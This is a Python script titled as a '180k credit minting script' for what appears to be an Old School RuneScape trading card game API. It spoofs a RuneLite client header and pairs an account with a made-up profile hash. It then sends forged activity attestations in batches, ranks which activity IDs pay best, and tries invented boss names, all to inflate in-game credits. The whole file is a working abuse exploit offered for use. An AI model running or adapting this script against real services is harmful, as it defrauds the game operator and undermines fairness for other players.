"""

180k Credit Minting Script 1 Hour Cooldown
        
        
"""
import json
import time
import urllib.error
import urllib.request
import uuid

A = 'https://api.osrs-tcg.net'
UA = 'RuneLite/1.7.14'
NAME, AH = 'god', '548695xxxx802492652'


def call(m, p, body=None, tok=None, cap=500, timeout=25):
    d = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(A + p, data=d, method=m)
    r.add_header('User-Agent', UA)
    r.add_header('Accept', 'application/json')
    if d is not None:
        r.add_header('Content-Type', 'application/json')
    if tok:
        r.add_header('Authorization', 'Bearer ' + tok)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as x:
            return x.status, x.read().decode('utf-8', 'replace')[:cap]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')[:cap]
    except Exception as e:
        return 0, str(e)[:70]


def mint():
    s, b = call('POST', '/api/v1/auth/pair/start',
                {'displayName': NAME, 'profileKeyHash': 'de' * 32,
                 'accountHash': AH}, cap=4000)
    return json.loads(b)['accessToken'] if s == 200 else None


def creds(t):
    s, b = call('GET', '/api/v1/me/state', None, t, cap=300000)
    try:
        return json.loads(b)['economy']['credits']
    except Exception:
        return None


TOK = mint()
now = int(time.time() * 1000)

print('=' * 72)
print('1. Batch amplification: N activity events in ONE request')
print('=' * 72)
for n in [1, 5, 25, 100]:
    before = creds(TOK)
    evs = [{'type': 'activity', 'at': now + i,
            'evidence': {'activityId': 'abyssal_sire', 'count': 500}}
           for i in range(n)]
    s, b = call('POST', '/api/v1/credits/attest',
                {'events': evs, 'idempotencyKey': str(uuid.uuid4()),
                 'displayName': NAME, 'accountHash': AH}, TOK, cap=200)
    after = creds(TOK)
    print(f'  {n:3d} events in one call -> credits {before} -> {after} '
          f'(delta {after-before:+d})  HTTP {s}')
    time.sleep(1.2)

print()
print('=' * 72)
print('2. Which activityIds exist, and what do they pay?')
print('=' * 72)
s, b = call('GET', '/api/v1/config/activities', cap=100000)
try:
    rules = json.loads(b)['chatRules']
    pays = sorted(((r['activityId'], r['credits']) for r in rules),
                  key=lambda x: -x[1])
    print(f'  {len(pays)} paid activities; top 8 by value:')
    for aid, cr in pays[:8]:
        print(f'    {aid:24s} {cr:>6} credits')
    print(f'  TOTAL per full sweep of every activity: '
          f'{sum(c for _, c in pays):,} credits')
except Exception as e:
    print('  parse failed:', e, b[:120])

print()
print('=' * 72)
print('3. A brand-new activityId the player has never done')
print('=' * 72)
for aid in ['totally_fake_boss', 'jad', 'tob', 'elysian_blob']:
    before = creds(TOK)
    ev = {'type': 'activity', 'at': now,
          'evidence': {'activityId': aid, 'count': 500}}
    s, b = call('POST', '/api/v1/credits/attest',
                {'events': [ev], 'idempotencyKey': str(uuid.uuid4()),
                 'displayName': NAME, 'accountHash': AH}, TOK, cap=200)
    after = creds(TOK)
    print(f'  {aid:20s} -> credits {before} -> {after} '
          f'(delta {after-before:+d})  HTTP {s}')
    time.sleep(1.0)

print()
print(f'FINAL {NAME} credits: {creds(TOK)}')